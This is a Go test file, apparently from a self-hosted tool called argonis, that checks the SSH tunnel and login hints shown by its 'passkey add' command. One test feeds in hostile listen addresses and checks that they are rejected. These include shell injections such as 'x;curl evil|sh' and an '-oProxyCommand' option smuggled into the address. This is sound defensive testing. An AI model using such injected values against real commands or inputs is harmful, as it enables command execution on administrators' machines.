package main

import (
	"path/filepath"
	"strings"
	"testing"

	"github.com/LightInn/argonis/internal/config"
	"github.com/LightInn/argonis/internal/store"
)

// Lancée sans l'environnement du service, « argonis passkey add » prend le port où le
// dashboard écoute vraiment, celui qu'il a publié à son démarrage (QA 9 : le banc écoutait
// sur 8661, le code proposait ssh -L 8661:localhost:8484).
func TestPasskeyTunnelUsesRunningPort(t *testing.T) {
	st, err := store.Open(t.Context(), filepath.Join(t.TempDir(), "a.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() })
	cfg := config.Config{Listen: "127.0.0.1:8484"}
	if got := webListen(t.Context(), cfg, st); got != cfg.Listen {
		t.Errorf("sans dashboard démarré : %q", got)
	}
	if err := st.SetMeta(t.Context(), store.MetaWebListen, "127.0.0.1:8661"); err != nil {
		t.Fatal(err)
	}
	got := loginHelp("http://localhost:8661", webListen(t.Context(), cfg, st))
	if !strings.Contains(got, "ssh -L 8661:localhost:8661 serveur") {
		t.Errorf("tunnel :\n%s", got)
	}
	// L'adresse publiée vient d'argonis-web : rien qu'un shell interprète n'entre dans la
	// commande que l'administrateur colle (relecture QA 9). L'adresse de la configuration
	// la remplace.
	for _, evil := range []string{
		"evil$(touch pwned):8484", "x;curl evil|sh #:1", "`id`:8484", "a b:8484", "-oProxyCommand=x:8484",
		"127.0.0.1:0", "127.0.0.1:65536", "127.0.0.1:08484", "127.0.0.1:84;84", "127.0.0.1",
	} {
		if err := st.SetMeta(t.Context(), store.MetaWebListen, evil); err != nil {
			t.Fatal(err)
		}
		if got := webListen(t.Context(), cfg, st); got != cfg.Listen {
			t.Errorf("%q repris tel quel : %q", evil, got)
		}
	}
	for _, ok := range []string{":8661", "0.0.0.0:8661", "[::]:8661", "[fd7a::5]:8661", "vpn.exemple.lan:8661"} {
		if !plainListen(ok) {
			t.Errorf("%q refusé", ok)
		}
	}
}

// Le tunnel proposé par « argonis passkey add » vise l'adresse où le dashboard écoute vraiment :
// une écoute sur une adresse précise ne répond pas sur localhost.
func TestTunnelTarget(t *testing.T) {
	for listen, want := range map[string]string{
		"127.0.0.1:8484":       "ssh -L 8484:localhost:8484 serveur",
		"localhost:9000":       "ssh -L 9000:localhost:9000 serveur",
		"0.0.0.0:8484":         "ssh -L 8484:localhost:8484 serveur",
		":8484":                "ssh -L 8484:localhost:8484 serveur",
		"[::]:8484":            "ssh -L 8484:localhost:8484 serveur",
		"100.64.0.7:8484":      "ssh -L 8484:100.64.0.7:8484 serveur",
		"[fd7a::5]:8484":       "ssh -L 8484:[fd7a::5]:8484 serveur",
		"[::1]:8484":           "ssh -L 8484:[::1]:8484 serveur",
		"vpn.exemple.lan:8484": "ssh -L 8484:vpn.exemple.lan:8484 serveur",
	} {
		got := loginHelp("", listen)
		port, _, _ := strings.Cut(strings.TrimPrefix(want, "ssh -L "), ":")
		if !strings.Contains(got, want) || !strings.Contains(got, "http://localhost:"+port+"/connexion") {
			t.Errorf("%s :\n%s", listen, got)
		}
	}
}

// L'adresse affichée est celle du dashboard réglé, avec son schéma : jamais un https forcé
// sur une adresse qui n'en a pas (QA : http://localhost:8613 devenait https://localhost:8613).
func TestLoginHelp(t *testing.T) {
	for _, c := range []struct {
		name, base, listen string
		want, not          []string
	}{
		{
			"domaine en HTTPS", "https://argonis.exemple.fr/", "127.0.0.1:8484",
			[]string{"https://argonis.exemple.fr/connexion"},
			[]string{"ssh -L", "localhost"},
		},
		{
			"localhost en clair", "http://localhost:8613", "127.0.0.1:8613",
			[]string{"http://localhost:8613/connexion", "ssh -L 8613:localhost:8613 serveur"},
			[]string{"https://"},
		},
		{
			"adresse IP en clair", "http://203.0.113.5:8484", "0.0.0.0:8484",
			[]string{"http://203.0.113.5:8484/connexion", "adresse IP", "ssh -L 8484:localhost:8484 serveur", "http://localhost:8484/connexion"},
			[]string{"https://203"},
		},
		{
			"domaine en clair", "http://argonis.exemple.fr", "0.0.0.0:8484",
			[]string{"http://argonis.exemple.fr/connexion", "demande HTTPS", "ssh -L 8484:localhost:8484 serveur"},
			nil,
		},
		{
			"écoute locale", "", "127.0.0.1:8484",
			[]string{"n'écoute que sur ce serveur", "ssh -L 8484:localhost:8484 serveur", "http://localhost:8484/connexion"},
			[]string{"https://"},
		},
		{
			"écoute sur toutes les adresses", "", "0.0.0.0:8484",
			[]string{"http://<adresse du serveur>:8484", "en clair", "ssh -L 8484:localhost:8484 serveur"},
			nil,
		},
		{
			"écoute sur un VPN", "", "100.64.0.7:8484",
			[]string{"http://100.64.0.7:8484", "ssh -L 8484:100.64.0.7:8484 serveur"},
			nil,
		},
	} {
		got := loginHelp(c.base, c.listen)
		for _, w := range c.want {
			if !strings.Contains(got, w) {
				t.Errorf("%s : %q manque dans\n%s", c.name, w, got)
			}
		}
		for _, n := range c.not {
			if strings.Contains(got, n) {
				t.Errorf("%s : %q de trop dans\n%s", c.name, n, got)
			}
		}
	}
}
